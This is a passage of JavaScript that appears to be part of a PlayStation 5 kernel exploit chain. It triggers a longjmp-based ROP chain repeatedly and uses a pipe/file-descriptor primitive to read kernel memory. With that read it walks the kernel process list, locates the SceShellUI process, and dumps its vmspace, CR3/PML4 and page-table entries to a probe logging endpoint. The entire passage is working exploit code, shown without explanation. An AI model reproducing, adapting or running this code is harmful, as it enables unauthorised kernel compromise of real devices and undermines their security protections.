stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-19', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-20', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-21', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-22', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (window.__PS5_FAST_BOOT && p12shProc !== 0n) p12prCur = 0n;
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-23', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-24', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-25', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-26', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
// SceShellUI vmspace + PML4 page read (reuse B/C with hitFd switch; no dup).
if (false) {
let p12shVmRd = 0; let p12shPml4 = 0n, p12shCr3 = 0n, p12shDmap = 0n; let p12shPml4Rd = 0; let p12shPdptVa = 0n, p12shPdptRd = 0;
if (p12FdOk(p12shVm)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000034000000340n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shVm);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x340); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shVmRd = stage_view.getUint32(RESULT_OFF, true);
p12shPml4 = p12fdReadQ(p12rtOut + 0x308); p12shCr3 = p12fdReadQ(p12rtOut + 0x310); p12shDmap = p12shPml4 - p12shCr3;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPml4);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x10000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPml4Rd = stage_view.getUint32(RESULT_OFF, true);
p12shPdptVa = p12shDmap + (p12fdReadQ(0x10000) & P12_PTE_ADDR_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdptVa);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x11000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdptRd = stage_view.getUint32(RESULT_OFF, true);
}
probePost('p12sh-vm', `proc=0x${p12shProc.toString(16)}|vm=0x${p12shVm.toString(16)}|ok=${p12FdOk(p12shVm) ? 1 : 0}|vmrd=0x${hex32(p12shVmRd)}|pml4=0x${p12shPml4.toString(16)}|cr3=0x${p12shCr3.toString(16)}|dmap=0x${p12shDmap.toString(16)}|pml4rd=0x${hex32(p12shPml4Rd)}|k1=${k1Count}`);
let p12shPml4Count = 0; let p12shPml4List = '';
for (let p12shI = 0; p12shI < 512; p12shI++) {
const p12shE = p12fdReadQ(0x10000 + p12shI * 8);
if ((p12shE & 1n) !== 0n) {
p12shPml4Count++;
if (p12shPml4List.length < 360) p12shPml4List += `${p12shI}:0x${p12shE.toString(16)},`;
}
}
probePost('p12sh-pml4', `rd=0x${hex32(p12shPml4Rd)}|entries=${p12shPml4Count}|list=${p12shPml4List}|k1=${k1Count}`);
let p12shPdptCount = 0; let p12shPdptList = '';
for (let p12shI = 0; p12shI < 512; p12shI++) {
const p12shE = p12fdReadQ(0x11000 + p12shI * 8);
if ((p12shE & 1n) !== 0n) {
p12shPdptCount++;
if (p12shPdptList.length < 460) p12shPdptList += `${p12shI}:0x${p12shE.toString(16)},`;
}
}
probePost('p12sh-pdpt', `pdpt=0x${p12shPdptVa.toString(16)}|rd=0x${hex32(p12shPdptRd)}|entries=${p12shPdptCount}|list=${p12shPdptList}|k1=${k1Count}`);
const p12shPdVas = [];
for (let p12shI = 0; p12shI < 512; p12shI++) {
const p12shE = p12fdReadQ(0x11000 + p12shI * 8);
if (!p12FastBoot && (p12shE & 1n) !== 0n && (p12shE & 0x80n) === 0n) p12shPdVas.push(p12shDmap + (p12shE & P12_PTE_ADDR_MASK));
}
const p12shRangeStr = (base) => {
let n = 0, s = '', start = -1, last = -1;
for (let i = 0; i < 512; i++) {
const e = p12fdReadQ(base + i * 8);
if ((e & 1n) !== 0n) {
n++;
if (start < 0) start = i;
else if (i !== last + 1) { s += (start === last ? `${start}` : `${start}-${last}`) + ','; start = i; }
last = i;
}
}
if (start >= 0) s += (start === last ? `${start}` : `${start}-${last}`);
return `count=${n}|ranges=${s}`;
};
let p12shPdR0 = '', p12shPdR1 = '', p12shPdR2 = '', p12shPdR3 = '', p12shPdR4 = '', p12shPdR5 = '', p12shPdR6 = '', p12shPdR7 = '', p12shPdR8 = '', p12shPdR9 = '', p12shPdR10 = '', p12shPdR11 = '', p12shPdR12 = '', p12shPdR13 = '';
if (p12shPdVas.length > 0) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[0]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR0 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-0', `va=0x${(p12shPdVas[0]||0n).toString(16)}|${p12shPdR0}|k1=${k1Count}`);
if (p12shPdVas.length > 1) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[1]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR1 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-1', `va=0x${(p12shPdVas[1]||0n).toString(16)}|${p12shPdR1}|k1=${k1Count}`);
if (p12shPdVas.length > 2) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[2]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR2 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-2', `va=0x${(p12shPdVas[2]||0n).toString(16)}|${p12shPdR2}|k1=${k1Count}`);
if (p12shPdVas.length > 3) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[3]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
